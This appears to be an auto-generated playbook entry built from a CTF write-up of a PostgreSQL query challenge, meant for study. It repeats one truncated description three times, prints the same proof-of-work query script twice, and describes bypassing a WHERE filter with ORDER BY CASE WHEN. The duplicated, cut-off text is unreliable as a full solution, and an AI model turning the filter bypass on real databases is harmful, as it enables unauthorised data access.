# pwn 150 sql

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FF32D932CAFC279E`
> Repository: p4-team/ctf
> Original path: 2016-02-05-sharif/pwn_150_sql/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-02-05-sharif/pwn_150_sql/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2016 02 05 Sharif
**Difficulty:** 

## Description

Our website executes your PostgreSQL queries. And flags are nicely formatted. ENG PL We are given address of webpage that executes our queries on CTF database. There is flag we are looking for in that database. Looks like that challenge is trivial, doesn't it? Unfortunatelly, there are two problems: we have to present PoW (proof of work) before each request query can't contain where, because otherwise engine will refuse to execute it Whatever, we start with getting column and table names from information_schema. We used simple script for that: Where may be forbidden, but ORDER BY is not, so we can easily substitute WHERE by it, using ORDER BY (CASE WHEN condition THEN 1 ELSE 0 END). Implemen

## Concept

Our website executes your PostgreSQL queries. And flags are nicely formatted. ENG PL We are given address of webpage that executes our queries on CTF database. There is flag we are looking for in that database. Looks like that challenge is trivial, doesn't it? Unfortunatelly, there are two problems: we have to present PoW (proof of work) before each request query can't contain where, because otherwise engine will refuse to execute it Whatever, we start with getting column and table names from information_schema. We used simple script for that: Where may be forbidden, but ORDER BY is not, so we can easily substitute WHERE by it, using ORDER BY (CASE WHEN condition THEN 1 ELSE 0 END). Implemen

## Objective

Reproduce the documented solution for pwn 150 sql and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- SQL (Pwn, 150p)
- SQL (Pwn, 150p) (command 2)

## Tools

python

## Phases

### analysis: SQL (Pwn, 150p)

Our website executes your PostgreSQL queries. And flags are nicely formatted. ENG PL We are given address of webpage that executes our queries on CTF database. There is flag we are looking for in that database. Looks like that challenge is trivial, doesn't it? Unfortunatelly, there are two problems: we have to present PoW (proof of work) before each request query can't contain where, because otherwise engine will refuse to execute it Whatever, we start with getting column and table names from in

```python
import requests, hashlib, time, sys

def query(sql):
    r=requests.get("http://ctf.sharif.edu:36455/chal/sql/")
    nonce=r.text.split("\n")[7].split(" ")[1]
    i=1
    s=""
    print "Looking for collision"
    start=time.time()
    while True:
        if i%1000000==0:
            print i
            print time.time()-start, "s"
        s=str(i)+nonce
        m=hashlib.sha1()
        m.update(s)
        if m.hexdigest()[0:5]=="00000":
            break
        i+=1
    print "Found collision: "+str(i)
    r=requests.post("http://ctf.sharif.edu:36455/chal/sql/", cookies=r.cookies,
            data={ "pow":str(i), "sql":sql } )
    print r.text
        

query(sys.argv[1])
```

### analysis: SQL (Pwn, 150p) (command 2)

Our website executes your PostgreSQL queries. And flags are nicely formatted. ENG PL We are given address of webpage that executes our queries on CTF database. There is flag we are looking for in that database. Looks like that challenge is trivial, doesn't it? Unfortunatelly, there are two problems: we have to present PoW (proof of work) before each request query can't contain where, because otherwise engine will refuse to execute it Whatever, we start with getting column and table names from in

```python
import requests, hashlib, time, sys

def query(sql):
    r=requests.get("http://ctf.sharif.edu:36455/chal/sql/")
    nonce=r.text.split("\n")[7].split(" ")[1]
    i=1
    s=""
    print "Looking for collision"
    start=time.time()
    while True:
        if i%1000000==0:
            print i
            print time.time()-start, "s"
        s=str(i)+nonce
        m=hashlib.sha1()
        m.update(s)
        if m.hexdigest()[0:5]=="00000":
            break
        i+=1
    print "Found collision: "+str(i)
    r=requests.post("http://ctf.sharif.edu:36455/chal/sql/", cookies=r.cookies,
            data={ "pow":str(i), "sql":sql } )
    print r.text
        

query(sys.argv[1])
```

## Source

- Repository: `p4-team/ctf`
- Path: `2016-02-05-sharif/pwn_150_sql/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-02-05-sharif/pwn_150_sql/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
